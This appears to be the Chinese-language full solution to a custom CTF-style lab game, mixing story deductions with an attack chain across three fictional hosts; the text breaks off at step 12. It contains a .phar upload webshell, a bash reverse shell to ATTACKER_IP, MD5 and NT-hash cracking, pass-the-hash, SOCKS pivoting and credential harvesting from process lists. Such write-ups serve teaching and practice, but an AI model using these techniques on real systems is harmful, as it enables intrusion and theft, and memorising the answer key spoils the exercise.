# BLACK ARCHIVE — 完整解答

> 只給正確的 payload、帳密、跟每一步的推理過程。不解釋「為什麼這樣設計」，
> 只解釋「為什麼答案是這個、為什麼不是別的」。設計理由見
> `../story-dev/attack_chain_design.md`；純操作記錄見 `walkthrough.md`。
>
> 三台主機：FRONTIER（172.20.1.10，host 對外開 8080/8025）→ RELAY
> （dmz 172.20.1.12 / internal 10.10.0.12，無 host port）→ ARCHIVE
> （internal 10.10.0.15，別名 `cairn.internal`，無 host port）。

---

## 一、FRONTIER

### 0. 只用瀏覽器：先進入故事

首頁有兩個入口。一是用電文給的三個名字搜尋索引；二是值班交接 07:20 那一行，Records 重發公告，三個案號的來電一律轉走。交接只是照時間排的四行流水帳，不說這三筆特別。從這裡一路點下去，不需要任何技術就能看到：

| 看到的 | 在哪裡 | 代表什麼 |
|---|---|---|
| 三筆案件的詢問一律轉 Records，每年重新公告 | 公告 REC-2555-012 | 有人在管這三筆，而且只管這三筆 |
| 25 筆裡只有這三筆有「內部轉移參照」 | 三筆的案件頁 | 三筆有共同點 |
| Farrow 在 2547-02-11 多一次「重新處理」，經手的是外部帳號 | Farrow 的處理歷程 | 就是開場電文說的那件事 |
| 兩個殖民地問的事不同，得到一字不差的回覆，而且回答了沒有人問的「遷移假影」 | Okafor、Wren 的「來函」與「回覆（副本）」 | 回覆是事先寫好的 |
| 回覆寄於 2547-01-09 與 01-15，匯入紀錄是 2547-02-11 | 同上，對照處理歷程 | 解釋比它要解釋的那次遷移早一個月 |
| 三筆附件都是 3 頁只剩 1 頁；其他結案案件一頁不缺 | 「附件目錄卡」 | 需要那些附件 |
| 死亡結案的附件規定是 2 頁，這三筆卻有 3 頁 | 公告 REC-2555-007，對照「附件目錄卡」 | 每一筆都多一張一般死亡案件不會有的紙 |
| 412 個名字只有 Farrow 沒有核對，另外請對方打分機 4120 | Farrow 的「來函」與「回覆（副本）」，2554 年 | 沒有新線索，跟公告 REC-2555-012 一致：有人只管這三筆。四位幼兒園同學都叫他 Dom，讓人知道有人記得他 |
| 標示作業送出 4 筆，只有 3 筆找得到案件 | 工單 SUP-3316，對照公告 REC-2555-012 | 可能還有第四筆，不在公開索引上。案號要到信箱才看得到 |
| 有一間專收結案案件物品的保管室 | 分機表，對照 Okafor 的「來函」與「回覆（副本）」 | 來函問卡片該找誰，答案存在，回覆沒有說 |
| Madrigal、Eridanus II、Skopje 都已經沒有行政單位，病歷與墓園紀錄沒有遷出 | 案件頁「殖民地」欄的連結，公告 REC-2555-006 | 沒有墳可開，沒有醫師可問，只剩文件 |
| Wren 從小左撇子，到府看診那天卻用右手畫圖 | Wren 的「來函」 | 看診看到的可能不是同一個孩子。這裡只能懷疑 |
| SPARTAN 的出身依新聞處的文字答覆：志願者 | 公告 PA-2555-006 | 官方說法。能不能連起來由玩家決定 |

**看過後面再回頭看才有意思的公告**（第一次看只是公事，不必看懂）：

| 公告 | 後面對上什麼 |
|---|---|
| MED-2555-007，培養的手掌不會做原本會的事 | Wren 的右手、夜班紀錄「手不記得怎麼抓」、CAIRN 102 第 4 項 |
| REC-2555-005，冷凍期間不計年齡 | 106 的低溫懸置：07-B 若還在，仍是十四歲 |
| REC-2555-011，審閱由最後以本人姓名經手的人負責，臨時人員也算 | 保存排程 4.2、第三個座位 |

**等技術人員進系統的時候，調查員可以排時間線**（公告頁最下面的「歷年公告」，對照案件頁）：

| 日期 | 發生什麼 | 出處 |
|---|---|---|
| 2547-01-09、01-15 | 兩封回覆一字不差，署名 Records | 「回覆（副本）」 |
| 2547-02-10 | Records 對全體說：舊參照編號對不到東西是正常的，不用開工單 | 公告 REC-2547-006 |
| 2547-02-11 | 紀錄匯入新索引；下午 SPINDLE 關機，之後舊資料無法再讀 | 處理歷程、公告 SYS-2547-009 |
| 2547-02-11 | Farrow 在匯入之後又被外部帳號重新處理 | 處理歷程 |
| 2547-03-20 | Records 第一次公告：三筆的詢問一律轉 Records，附件不受理調閱 | 公告 REC-2547-011 |

- 回覆最早，匯入在後。**所以那段文字在 01-09 以前就準備好了**，應該有人在那之前交代過。
- 回覆與公告都是 Records 出面，只有 02-11 那一次是外部帳號。**所以要分兩件事查：誰定的文字、誰在關機當天動了 Farrow。**
- 公告只能證明先後，不能證明動機。家屬詢問的說法統一、舊系統汰換，單獨看都可以是正常行政。

**進信箱後要找的東西**：(1) 01-09 以前，Records 寄給服務台的信；(2) 02-10 到 02-11，跟三筆案件有關的信；(3) 02-11 之後，誰簽了 SPINDLE 除役。信箱裡三件都有。

**合理的替代解釋**：`welcome.txt` 提過更早的 SPINDLE 遷移批次，RELAY 上也有 2540 年的稽核提到批次匯入，所以日期本身還不能證明說謊，只能證明這句話不是針對來函寫的。

**調查員現在能說**：「我需要這三筆的附件，在 `roster` 主機的 `/var/backups/roster/intake/`。」

**頁面怎麼找**：工單 SUP-3306 說收件頁只是從選單拿掉，改名前叫「上傳」，網址沒改，開法跟其他頁一樣。其他頁都是 `?page=英文名稱`，所以是 `?page=upload`。用 `ffuf` 掃 `?page=FUZZ` 也找得到，但不是必要的。

**為什麼是 `.phar`**：`todo.txt` 說只擋了掃描報告列出的腳本副檔名，白名單沒做；工單 SUP-3271 說網頁伺服器必須保留執行 `.phar` 的設定。兩件事合起來，就知道該試哪一種。

### 1. 立足點：Case File Intake 上傳漏洞（只有 `.phar` 繞得過）

這一輪上傳有一份**副檔名黑名單**：`php php3 php4 php5 php6 php7 php8 phps pht phtm phtml inc shtml cgi pl py sh asp aspx jsp htaccess` 全被擋，檔名中間出現也算（`.php.jpg` 一樣被擋）（回「不允許的檔案類型」）。`getimagesize()` 檢查**還在**（純 PHP payload 無圖片檔頭被拒）。但黑名單漏了 `.phar`，而 nginx 的 handler 正好把 `\.(php|phtml|phar)$` 都丟給 php-fpm（fpm 的 `security.limit_extensions` 也放行 `.php .phtml .phar`）——所以唯一同時「繞過黑名單」又「被當 PHP 執行」的副檔名就是 `.phar`。其他變形會直接回「不允許的檔案類型」，不會出現看似成功、其實不執行的結果。檔名會轉成小寫存檔。

payload 要用合法 GIF 檔頭（`getimagesize()` 只看檔頭）後面接 PHP，存成 `.phar`：

```bash
printf 'GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\x00\x00\x00\x00<?php system($_GET["c"]); ?>' > shell.phar
curl -F "file=@shell.phar;type=image/gif" "http://TARGET:8080/?page=upload"
curl "http://TARGET:8080/uploads/shell.phar?c=id"
# uid=33(www-data)
```

拿到 shell 後依序讀三樣東西：

```bash
# 附件：目錄卡寫的位置。三筆各剩第 1 頁與抽頁單，其他結案案件沒有抽頁
curl "http://TARGET:8080/uploads/shell.phar?c=cat+/var/backups/roster/intake/*"

# (a) 故事回饋：T. Reyes 的私人筆記，不在 webroot 下，LFI 的 basename() 碰不到，只有 RCE 讀得到
curl "http://TARGET:8080/uploads/shell.phar?c=cat+/var/backups/roster/reyes_scratch.txt"
# 只有三筆編號跟三次一樣的回答，不下結論；「其他已結案案件都沒有這個欄位」要自己用 ?page=search 驗證

# (b) 關鍵：讀 webmail 原始碼，拿到帳號密碼的 digest
curl "http://TARGET:8080/uploads/shell.phar?c=cat+/opt/webmail/webmail.py"
```

**推理節點：附件說了什麼**

- 三筆的第 3 頁都是「內部移轉單」，編號就是案件頁上的 `SPINDLE-7-xxxx`，日期 2517-09。紙本單據在 2517 年就有這個編號，所以它不可能是 2547 年遷移產生的假影。官方說法到這裡被直接推翻。
- 結案通知的日期分別是 2517-11-24、12-03、12-30，都在移轉單之後。**移轉發生在死亡結案之前。**
- 三個殖民地的死因用詞完全相同。這一點單獨不成立：通知是同一個單位寫的，可能只是公文用語。要到 CAIRN 102 才有意義。
- 第 2、3 頁在 2547-02-11 抽出，依據是寄到 `sysadmin` 信箱的一封信，移送單位空白。只有 Farrow 那份在 2547-02-19 歸還，這個日期會在最後一份文件背面再出現一次。

**推理節點：2517 年 9 月就有人知道這些孩子年底前會死**

| 事實 | 出處 |
|---|---|
| 三筆內部移轉單都是 2517-09 | 附件，要 shell |
| 結案日 11-24、12-03、12-30 | 附件，要 shell |
| Wren 那年十月才開始不舒服，Okafor 十一月剛生病 | Brandt、Dumont 來函，公開網站 |
| 死亡結案規定兩頁，沒有移轉單；其他結案案件也沒有 | 公告 REC-2555-007、其他附件 |

**因為移轉單早於生病，而且三個殖民地都一樣，所以死亡是事先安排的。** 可能是孩子本人先被移走，也可能是單據先備好，兩種都成立。是哪一種，RELAY 的夜班紀錄才能決定。

- 「死後補單、日期倒填」：編號 0087、0119、0142 對應的結案日是 12-30、12-03、11-24，順序相反。照結案補單不會這樣編號。
- 「轉院」：九月還沒有生病，十月也是醫師到府看診。
- Farrow 的發病時間在第一台查不到，但三筆單據與另外兩筆同一批，結論不變。

**調查員現在能說**：「我需要 `sysadmin` 的信箱，要找 2547-02-11 08:40 那封信。」

### 2. 破解 webmail 密碼：`sysadmin` / `B2-4301-70122611`

**會合點：缺一半都過不去。** 推理這一半只用瀏覽器就能完成。`accounts.txt`（支援工單頁的共用筆記有連結）寫明範本是「大樓-分機-八個隨機數字」；工單 SUP-3266 的 Records 登入卡 `B4-4120-` 可以對照。同一份筆記說 `sysadmin` 是服務台的共用帳號、還在用當初那張卡。通訊錄上服務台在 Building 2，分機 4301，所以密碼是 `B2-4301-` 加八個數字。工單 SUP-3266 與 `todo.txt` 是同一件事的旁證。技術這一半是上一步 webshell 讀到的 digest。只有 digest 時，密碼不在任何字典檔裡；只有格式時，還有一億種可能，在登入頁一個個試並不實際。`accounts.txt` 也說 `devuser` 已輪替、`deploy` 已停用，是死線索，並說密碼以 MD5 寫在 webmail 程式裡、跟 ROSTER 同一台主機，所以要去讀的就是 `webmail.py`。

真正的密碼存在 `/opt/webmail/webmail.py`（上一步用 webshell 讀出來的）：這一輪 webmail 不再明文比對，改存**無鹽 MD5**：

```python
USERS = {
    "sysadmin": "5c7da212ccd2405e03e3857b5223e504",   # unsalted md5
    "devuser":  "09c22362404c714872bd726ab42a6bef",   # 已輪替，死線索
}
# 登入檢查：md5(pw) == digest
```

用推出來的格式做 mask 破解（MD5 = mode 0，幾秒到幾十秒）：

```bash
echo 5c7da212ccd2405e03e3857b5223e504 > h.txt
hashcat -m 0 -a 3 h.txt 'B2-4301-?d?d?d?d?d?d?d?d'
# 或 john --format=raw-md5 --mask='B2-4301-?d?d?d?d?d?d?d?d' h.txt
# 5c7da212ccd2405e03e3857b5223e504:B2-4301-70122611
```

結果 `sysadmin / B2-4301-70122611`。這組**只開 webmail**——各主機密碼不再重用（舊版那套「`admin123` 到處通」已經拆開）。`devuser` 那個 digest 用不到（帳號已輪替），別浪費時間。

信件內容在 `/opt/webmail/content.py`，只有 `webmail` 這個系統帳號讀得到，`www-data` 會得到 Permission denied，所以沒有不破密碼就讀信的捷徑。

### 3. Webmail 登入

```bash
curl -c cookie.txt -X POST "http://TARGET:8025/login" --data "user=sysadmin&pass=B2-4301-70122611"
curl -b cookie.txt "http://TARGET:8025/inbox"
```

閒置 20 分鐘會自動登出，`/inbox` 回 302 就是要重新登入。

沒有 `/debug` 環境變數洩漏可以抄捷徑，也沒有繞過登入直接讀信箱的路——讀信箱唯一的路就是上面推出來的密碼。

28 封信裡 7 封跟劇情有關，關鍵的幾封：
- **"LEDGER Terminal Access"**：先給一個死線索帳號 `svc-relay / R3lay!Access9`（信裡說已停用），但同一封信接著給出真正可用的一組——SYS-4419 把 gateway 的 SSH 認證跟 ROSTER 拆開之後，RELAY 上共用的值班登入被重設成 `sysadmin / Ldgr-Duty#4471`（跟 webmail 的 `B2-4301-70122611` 不是同一組）。這是進 RELAY 的鑰匙。
- `root/S3cretDB!2024`（LEDGER sandbox DB，跟後面 RELAY 的 MariaDB root 密碼互相印證）
- 巢狀引言的多部門工單串，N. Okafor（Records，temp. migration support）當下就抱怨過 `transfer_ref` 對不起來、被上級用「已知的 migration artifact」打發——這是 N. Okafor 這個名字第一次出現在玩家眼前，也是 LONGSHORE 身分鏈的第一環（見下方附錄）。
- **「四筆結案附件，今日抽頁」（2547-02-11 08:40）**：抽頁單上寫的那封信。要抽的不是三筆，是**四筆**：多一個公開索引查不到的 `OCPA-R4-10733`。案件資料改由 LEDGER 保存，所以下一站是 RELAY，要查的是 10733 是誰。
- **「結案案件詢問：固定回覆文字」（2547-01-07）**：Records 規定三筆案件不論問什麼都用同一段文字。前面「回覆是事先寫好的」這個假說在這裡得到證實。

**推理節點：為什麼「這只是遷移假影」這句官方說法值得懷疑**

「已知的遷移假影」（known migration artifact）這幾個字，是不同的人在不同時間問到的同一句回答：`reyes_scratch.txt` 裡 Reyes 問了 records 一次、主管兩次，三次都一樣；他寄給 K. Torres 的信裡又一次；N. Okafor 在除役工單串裡也被回了同一句。`welcome.txt`、`todo.txt` 和 公告 REC-2547-006 用詞不同，但意思相同：別管它，別開工單。這些文件都不點出這個一致性，要玩家自己對照。

- **有人統一口徑，這一點已經確定**：1 月 7 日的信就是規定那段文字的指示，不再只是推論。
- **「遷移假影」不成立，這一點也確定**：2517 年的紙本移轉單上已經有同一個編號。
- **還不能確定的是誰、為什麼**：指示由 Records 發出，但移送單位刻意留白。「單純照規定辦事」與「知道內情而掩蓋」在這個階段分不出來，要到後面兩台才有證據。

---

## 二、Pivot 進 RELAY

FRONTIER shell 只是一次性 webshell，要先升級成互動式 shell 才能用密碼登入 SSH：

```bash
curl "http://TARGET:8080/uploads/shell.phar?c=bash+-c+'bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261'"
# 攻擊機這邊先起 listener：nc -lvnp 4444
python3 -c 'import pty; pty.spawn("/bin/bash")'   # 升級成真正的 TTY，否則 ssh 密碼提示打不進去
ssh sysadmin@172.20.1.12   # 密碼 Ldgr-Duty#4471（webmail 收件匣 SYS-4419 那封信給的，不是 webmail 的 B2-4301-70122611）
```

relay 沒有映射任何 host port，但跟 frontier 在同一個 dmz 網段（172.20.1.0/24），container 間互通，不需要額外設定。

---

## 三、RELAY

### 登入後先看 `~/duty_log.txt`

登入畫面就指向這份值班日誌。它給出這台要做的每件事的理由：

- 前一晚 Records 打電話問有沒有人查過 `OCPA-R4-10733`。信箱裡的第四個編號，現在仍有人在盯。
- 案件索引、遷移紀錄、來信登記簿都在本機的 MariaDB；API 只放四筆測試用，而且 Records 特別要求別放 10733。所以要查 10733，就查資料庫。
- sandbox 與正式索引同一台伺服器、同一組 root。所以信箱那封「LEDGER sandbox」給的帳密可以用。
- 同步設定在 `/etc/ledger/`，帳密原本寫在裡面。稽核後值班帳號讀不到，狀況改看 `/api/health`（見第 6 步）。
- 2554-02-11 有一封 `CR-2547-0031` 的年度提醒被退回。日期跟 Farrow 被重新處理是同一天，代表那天留下的事到 2554 年還沒有結案。`outbound_notices` 裡有同一個編號。
- 卷宗的其他內容送去 CAIRN，而且只有這台連得到。所以下一站是 CAIRN，要從這台轉過去。

### 4. LEDGER API

```bash
curl http://127.0.0.1:3000/api/cases          # 只回摘要，並註明這裡只有四筆、完整索引在資料庫
curl http://127.0.0.1:3000/api/cases/1        # 完整紀錄：Eli Okafor，transfer_ref SPINDLE-7-0119
curl http://127.0.0.1:3000/api/cases/2        # Talia Wren，SPINDLE-7-0142
curl http://127.0.0.1:3000/api/cases/3        # Dominic Farrow，SPINDLE-7-0087
curl http://127.0.0.1:3000/api/cases/4        # Priya Anand，無 transfer_ref（對照組）
curl http://127.0.0.1:3000/api/cases/5        # 不是案件，是系統帳號 ledger-cairn-sync
curl http://127.0.0.1:3000/api/health         # archive_fileshare：degraded 與 last_checked（不給位址；時間會變，見第 6 步）
```

**記下 case_ref↔姓名對照表，後面全程要用**：`OCPA-R4-11902=Okafor`、`11944=Wren`、`11887=Farrow`、`10733=Voight`（Voight 只在 relay DB 背景資料出現，前台搜尋查不到）。

### 5. MariaDB

```bash
mariadb -h relay.internal -u root -p'S3cretDB!2024' --skip-ssl ledger
```

**兩個容易打錯的地方**：
- 在 RELAY 上直接 `mariadb -u root -p'S3cretDB!2024' ledger` 即可；`localhost`、`127.0.0.1`、`relay.internal` 都接受這組密碼。
- 從攻擊機用新版 client 連線時，可能出現 `ERROR 2026 ... SSL is required`，加 `--skip-ssl`。

```sql
SELECT * FROM service_accounts;
-- CAIRN Fileshare / sysadmin / cairn.internal —— 密碼欄存的是 NT hash 094a00b344f30bd97254e4626887f893，
--   不是明文（稽核後 plaintext 不再留在這裡），備註寫「crack 它，或 pass-the-hash」。見第七步破解。
-- Gateway Maintenance SSH / backup / bkp_9Vq2-Lr7Tz / relay.internal —— 一組明文的次要 SSH 帳密
--   （獨立的第二條路徑，不是主線必經）。注意 backup 的密碼已不再是 backup/backup。
SELECT * FROM dependent_case_index;  -- 更多背景案件（含 Samuel Voight）
SELECT * FROM system_migration_log;  -- 第一次點名 ONI Section III / Cmdr. Petrov
SELECT * FROM correspondence_register;  -- 來信登記；10733 只有一筆「來信 0 封」
SELECT * FROM register_enclosures\G    -- 隨信附件：夜班紀錄、作業本、清單
SELECT * FROM reindex_batches;          -- 遷移前誰經手了哪一批（第三個座位的必要前提）
SELECT * FROM outbound_notices;         -- CR-2547-0031 的通知，10:19 撤回
```

### 推理節點：躺在那張床上的是誰

`register_enclosures` 裡 M. Tesfaye 的夜班紀錄：

- 病人記得抓黃蜂，也記得十四個瓶蓋各是哪裡來的。所以他有那個孩子的記憶，不是隨便找來的另一個孩子。
- 2515-10-02 縫過九針的左前臂沒有疤，縫的人就是寫紀錄的人。所以身體不是那個孩子的身體。
- FRONTIER 的移轉單是 2517-09，死亡是 12 月。所以原本的孩子在病倒之前就已經移走。

**因為記憶是他的、身體不是他的，而且移轉早於死亡，所以床上的是頂替的人。** Marlow 醫師的「疤會淡」只解釋得了看不清楚，解釋不了九針摸不出來。機制要到 102 才證實。

### 推理節點：為什麼第四筆整份抽掉

2547-01-07 的四筆清點：前三筆有來信（5、29、7 封），準備答覆文字；10733 從未收到來信，不需準備。02-11 抽頁時前三筆只抽第 2、3 頁，10733 全部抽掉，連目錄都刪。**因為有人問的要留一頁應付、沒有人問的不用留，所以差別只在有沒有人會問。**

### 推理節點：不是因為 Skopje 失陷

最合理的無辜解釋是撤離作業。排除它的證據有兩項：02-11 抽頁的四筆分屬三個殖民地；遷移紀錄 2548-01-09 寫明 Skopje 結案案件 38 件，只有 11887 在遷入後被重新處理。撤離作業不會只碰一件。

### 5b. 破解 SMB 密碼 / pass-the-hash：`sysadmin` / `microfilm`（NT hash 來自上面 `service_accounts`）

`service_accounts` 的 CAIRN Fileshare 那列存的是 archive passdb 裡的 **NT hash**，不是明文。兩條路都行：

```bash
# (a) 破解
echo 094a00b344f30bd97254e4626887f893 > nt.txt
hashcat -m 1000 -a 0 nt.txt rockyou.txt      # 094a...:microfilm
# (b) 不破直接 pass-the-hash（hash 放在密碼的位置）
smbclient //cairn.internal/confidential -U 'sysadmin%094a00b344f30bd97254e4626887f893' --pw-nt-hash ...
```

這組 SMB 密碼（`microfilm`）跟 webmail（`B2-4301-70122611`）、RELAY SSH（`Ldgr-Duty#4471`）三者各不相同——各主機一組，不能靠重用跳步。

`system_migration_log` 裡還有一筆 2540 年 Records Compliance Office 的正式結案回應：「查過了，是批次匯入的假影，沒有異常」。

**推理節點：官方稽核 vs 你自己找到的證據**

你在上一步已經親眼看過 `transfer_ref` 的模式，只出現在特定幾筆案件上，不是隨機雜訊。

**為什麼這裡誠實地無法確定**：這筆結案回應只有結論，沒有留下當年實際調查過程的任何紀錄——「失職」（隨便看一眼就結案）跟「刻意淡化」（其實查出東西但選擇不寫）在這個階段的證據下會產生一模一樣的輸出：一句簡短的官方結論，沒有過程紀錄可以分辨。跟後面 07-B 身分還原不一樣——那裡有殖民地/年齡兩個獨立資料點可以交叉比對，這裡只有一個結論、沒有第二個獨立資料點。**誠實的結論是「無法確定」**，要等 ARCHIVE 的 `cairn_access_log_extract.txt` 跟 root 文件才有更多證據。

`service_accounts` 沒有 CAIRN Records Terminal 的帳密，要去查檔案系統。

### 6. 狀態檢查作業洩漏的帳密

`/etc/ledger/sync.conf` 只有 `ledger-sync` 帳號能讀，值班帳號會得到 `Permission denied`。日誌 2547-03-04 說明原因：稽核要求收緊，要看 CAIRN 狀況改看 `/api/health`，每幾分鐘更新一次。

**怎麼想到的**：`/api/health` 的 `last_checked` 一直在變，所以這台主機上有一個作業固定去問 CAIRN。它要登入，就要帶著同一組帳密。檔案讀不到，執行中的指令看得到。

```bash
curl -s http://127.0.0.1:3000/api/health      # 隔幾分鐘看兩次，last_checked 會變
while :; do ps -eo user:12,args | grep '[u]sername='; sleep 1; done
# ledger-sync  curl ... -d username=administrator -d password=Records!Access99 http://cairn.internal:8080/shares/status
```

作業每輪約 20 秒，休息 160 秒，所以最多等三分鐘。要抄的網址已經不存在，每次都重試到放棄，狀態才會一直是 `degraded`。`pspy` 也看得到。

**沒有別的路**：`backup`、`mysql`、`www-data` 都讀不到設定檔與檢查腳本，資料庫的 `LOAD_FILE()` 回傳 NULL。

這組帳密跟 `service_accounts` 是兩條刻意分開的發現管道：`service_accounts` 只給 CAIRN Fileshare（而且是 NT hash，要破或 PtH，見 5b）。等這一步的時候，資料庫五張表與三個 SMB 分享都可以先看。

---

## 四、Pivot 進 ARCHIVE

relay 沒裝 `smbclient`，SMB/HTTP 操作要用攻擊機自己的工具，所以要把攻擊機接進 internal network，不是單純轉發：

```bash
# 在 relay 的 shell 裡，開一個反向 dynamic SOCKS 轉發回攻擊機自己的 sshd
ssh -R 1080 <攻擊機帳號>@ATTACKER_IP -N
# 攻擊機這邊要先確保自己有在跑 sshd
```

之後攻擊機自己的工具都透過 `proxychains4`（指向 `socks5 127.0.0.1 1080`）打，能碰到只在 internal network 上的 archive。

---

## 五、ARCHIVE

### 7. SMB 列分享

```bash
proxychains4 smbclient -L //cairn.internal/ -U sysadmin%microfilm
# public / confidential / backups
# （不破密碼也行，直接 pass-the-hash）：
proxychains4 smbclient -L //cairn.internal/ -U 'sysadmin%094a00b344f30bd97254e4626887f893' --pw-nt-hash
```

密碼 `microfilm`（或 NT hash `094a…`）是第 5b 步從 relay DB 破出來/取得的，**不是** webmail 或 SSH 那兩組。不要加 `-m NT1`：archive 的 `smb.conf` 是 `server min protocol = NT1`，意思是**連** SMBv1 都收，但一樣收到 SMB3，預設參數就能連。新版 smbclient 加了 `-m NT1` 反而報 `NT_STATUS_INVALID_PARAMETER_MIX`（用戶端自己的最低版本是 SMB2）。真的要走 SMBv1，用 `--option='client min protocol=NT1' --option='client max protocol=NT1'`。

### 8. public（guest，免密碼）

```bash
proxychains4 smbclient //cairn.internal/public -U guest% -c "ls"
```

`records_retention_schedule.txt` 值得注意，但要小心不要跟 root 文件的機制講反：一般結案案件 30 年後會被排入銷毀複審排程（Eli/Wren 這類 2517 年結案的案件，30 年後正好落在 2547 年）；**但 disposition-hold 記錄（Farrow/07-B 那份低溫懸置單位）明文排除在這個常規複審排程之外**，只有在「持有系統本身被除役/遷移時」才會一併被拉出來做保管狀態複查——這才是對應 root 文件「SPINDLE 除役的標準檔案檢查把 07-B 列入審查清單」的真正觸發路徑，兩者是平行但不同的機制，只是剛好都落在 2547 年。

同一份排程的 **4.2** 是結局的關鍵：每個發送範圍的審閱人，是最後一位以本人姓名經手該檔案的人，以審查表開立時為準；共用帳號不計，臨時人員算。`meeting_notes_disposition_q1.txt` 提到 5 月 21 日計畫對外公開。

### 9. confidential（`valid users = sysadmin`）

```bash
proxychains4 smbclient //cairn.internal/confidential -U sysadmin%microfilm \
  -c "get acquisition_directive_excerpt.txt; get cairn_access_log_extract.txt; \
      get spartan_designation_crosscheck.txt; get descriptions_on_file_11944.txt; \
      get cairn_backup_key"
```

- `acquisition_directive_excerpt.txt`：**SPARTAN-II 名稱正式出現**——這批人員編入既有的 SPARTAN-II 計畫（Section III 內部代號，2511 年起使用），從 150 名候選人裡選出這 75 名執行帶離，動機是殖民地叛亂風險，不是為了星盟（那時候星盟根本不在任何人的擔憂清單上）。這份文件只講「為什麼帶走、怎麼掩蓋」，不講候選人後來怎麼了。
- `cairn_access_log_extract.txt`：`i.petrov` 在 2547-02-11 10:03 先 `RECORD_VIEW` 了 106（Farrow 的低溫轉移授權），10:19 對「07-B」做了一筆 `CUSTODY_STATUS_SET`——注意這裡動的是一個獨立的保管狀態欄位，不是 106 這份文件本身的內容。不解答「為什麼」，只證明「他那天確實碰過那個欄位」，跟 root 文件互相印證。
- `spartan_designation_crosscheck.txt`：一份法定保留審查的內部比對備忘，只給 case_ref 對現役 Spartan 編號、**完全沒有姓名**（見下方「案件結果重建」）。
- `descriptions_on_file_11944.txt`：不同年代對 Wren 的描述，見下方「病床上的孩子」。
- `cairn_backup_key`：真的 RSA 私鑰，拿到 archive 本機 shell 的唯一方式，但**有通行碼**，現在還不能用。
- `legacy_service_credentials.txt`：最後一段寫明這把金鑰的通行碼不在分享區，登記在 07-B 的保管紀錄裡，也就是終端機上封存的 106。

### 10. SSH（key-only，密碼登入被關掉了）

```bash
# 通行碼 VLT-7730-quarry-ember-52，要先完成第 12 步調閱 106 才拿得到
chmod 600 cairn_backup_key
proxychains4 ssh -i cairn_backup_key sysadmin@cairn.internal
```

archive 的 sshd 被獨立加固過：`PasswordAuthentication no`，連 SMB 的 `microfilm` 對這台 SSH 也完全無效（`Permission denied (publickey)`），Samba 不受影響、繼續吃 `microfilm`——這是刻意設計，逼玩家一定要先進 SMB confidential 拿到這把 key，不能靠任何密碼跳過。金鑰本身加密，通行碼只寫在封存的 106 裡，所以沒有推出 07-B 是誰就進不了這個 shell。

### 11. backups（guest，操作失誤留下的東西）

```bash
proxychains4 smbclient //cairn.internal/backups -U guest% \
  -c "get casualty_log_partial.txt; get training_roster_fragment.txt; \
      get foia_review_2553.txt; get dependent_notification_fragment.txt; \
      get n.okafor_badge_photo.jpg; get correspondence_11887_transcripts.txt; \
      get property_room_cabinet2_count.txt; get print_2-12_reverse.jpg"
```

- `casualty_log_partial.txt`：四筆 augmentation 結果，**只有 case_ref，沒有姓名也沒有 Spartan 編號**。
- `training_roster_fragment.txt`：只有訓練代號 + 殖民地 + 年齡，不給姓名——「cohort 07」的殘存片段：
  ```
  07-A  Eridanus II  6
  07-B  Skopje       6
  07-C  Madrigal     6
  07-D  Eridanus II  7
  ```
- `foia_review_2553.txt` / `dependent_notification_fragment.txt` / `n.okafor_badge_photo.jpg`：LONGSHORE 身分鏈的其餘部分，見下方附錄（optional，不影響主線）。
- `correspondence_11887_transcripts.txt`：Farrow 母親四封信的謄本。
- `property_room_cabinet2_count.txt`：物品保管室 2 號櫃清點表。
- `print_2-12_reverse.jpg`：Eli 照片的背面。

### 推理節點：病床上的孩子（optional，佐證 102）

不靠 102 也能懷疑死在家裡的不是原本的孩子：

- **Wren**：2515 年的入學卡寫左撇子、左眉有疤；2517-10 醫師到府看診寫無疤痕、用右手畫圖；2526 年軍醫體檢又寫左眉舊疤、入伍前即有、左撇子。疤不會消失再出現，所以中間那次看的不是同一個人。
- **Farrow**：母親的信說他四歲弄壞過門、徒手抓住黃蜂，臨終前卻安靜有禮、握不住湯匙。這跟 104 裡 Kade 說的「最凶的六歲小孩、反應最快」一致，可以當 07-B = Farrow 的旁證。

**替代解釋**：Marlow 醫師說生病就是會這樣，對 Farrow 說得通，所以 Farrow 單獨不成立。疤痕那一項病情解釋不了，要靠 Wren。

### 推理節點：「沒有保管任何物品」（optional）

- relay `correspondence_register`：Okafor、Farrow、Wren 三家要求領回物品，一律得到 C-2「沒有保管物品」；其他家屬同樣的要求會轉 C-9 給物品保管室，也真的領得回去。
- 保管室清點表：東西都在 2 號櫃，三家的 C-9 收件數都是 0。保管室從來不知道有人問過。
- 同一張表：10733、11887、11902、11944 四箱來自三個殖民地，卻同一天收到，收到時已封箱。這四個案號正好是傷亡紀錄上的四筆。

**能推到哪裡**：這四筆從一開始就被另外處理。是誰讓信件組固定回 C-2，沒有文件寫，不要替遊戲下結論。

**跟 102 的矛盾**：102 規定結案後要確認「未要求驗屍」「家屬無未結詢問」，但登記簿上 Wren 家在 2517 年 12 月就兩次要求驗屍。

### 推理節點：案件結果 + Spartan 編號重建（跨兩個存取層級）

`casualty_log_partial.txt`（backups，guest 權限）跟 `spartan_designation_crosscheck.txt`（confidential，要 sysadmin 密碼）都只用 case_ref，**兩份都不寫姓名**，而且存取權限不同——不是同一份文件的兩個部分。要把三樣東西攤開對表：

1. **case_ref → 姓名**：第 4 步（LEDGER API）已經記下的對照表——`11902=Okafor`、`11944=Wren`、`11887=Farrow`、`10733=Voight`。
2. **case_ref → 結果**（`casualty_log_partial.txt`）：`11902` augmentation failure, deceased；`11944` successful, active service；`11887` failure, discharged, permanent disability（有爭議，見下）；`10733` successful, active service。
3. **case_ref → 現役編號**（`spartan_designation_crosscheck.txt`）：`11944 = Spartan-108`；`10733 = Spartan-128`。

**拼出來**：Eli Okafor 死亡；Talia Wren 現役、編號 Spartan-108；Samuel Voight 現役、編號 Spartan-128；Dominic Farrow 的結果有爭議（見下方推理節點）。這個結論沒有任何一份文件單獨講過，是三份資料對表出來的——姓名對照免密碼、結果只要 guest SMB、編號卻要 sysadmin 認證，存取難度隨資訊敏感度遞增。`casualty_log_partial.txt` 那句「Active service designations are not to be cross-referenced against current Spartan service rosters outside of Section III」不只是氣氛文字，`spartan_designation_crosscheck.txt` 本身就是那句警告所描述的行為留下的紀錄——這也是為什麼這份比對筆記被收進限閱層級更高的 confidential share。

### 12. 登入 CAIRN Records Terminal

```bash
proxychains4 curl -c cairn_cookies.txt -X POST cairn.internal:8080/login \
  -d "username=administrator&password=Records!Access99"
# 302 + Set-Cookie: cairn_session=...，存進 cairn_cookies.txt
proxychains4 curl -b cairn_cookies.txt cairn.internal:8080/dashboard
